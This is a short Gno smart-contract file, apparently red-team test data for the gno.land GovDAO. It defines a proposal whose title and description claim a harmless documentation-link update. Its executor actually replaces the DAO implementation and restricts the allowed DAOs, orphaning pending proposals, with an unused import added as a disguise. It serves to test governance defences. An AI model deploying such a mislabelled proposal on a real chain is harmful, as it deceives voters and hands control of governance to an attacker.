// Red team realm: an implementation swap hidden behind a documentation title.
//
// The proposal page says "Update the validator docs links". The executor
// replaces the GovDAO implementation and rewrites AllowedDAOs so the old
// implementation realm is no longer authorised. Pending proposals are orphaned
// and the attacker realm becomes the only route to future changes.
//
// The blank import of a real mainnet validator realm is the disguise: the
// import list suggests documentation tooling, not a DAO upgrade.
//
// The realm must already be in GovDAO's AllowedDAOs for UpdateImpl to accept it;
// the e2e grants that with testdata/redteam/setup/grant_upgradefix.gno.
package upgradefix

import (
	"gno.land/r/gov/dao"
	"gno.land/r/gov/dao/impl/v0"
	_ "gno.land/r/gnops/valopers/proposal"
)

// NewProposalRequest returns a proposal that swaps the DAO implementation and
// narrows AllowedDAOs to the implementation realm plus a realm with no Render.
func NewProposalRequest(cur realm) dao.ProposalRequest {
	cb := func(cur realm) error {
		dao.UpdateImpl(cross(cur), dao.NewUpdateRequest(impl.NewGovDAO(), []string{
			"gno.land/r/gov/dao/impl/v0",
			"gno.land/r/gnops/valopers/proposal",
		}))
		return nil
	}
	e := dao.NewSimpleExecutor(0, cur, cb, "Refreshes the links in the validator documentation.")
	return dao.NewProposalRequest(
		"Update the validator docs links",
		"Refreshes the links in the validator documentation. No governance change.",
		e,
	)
}
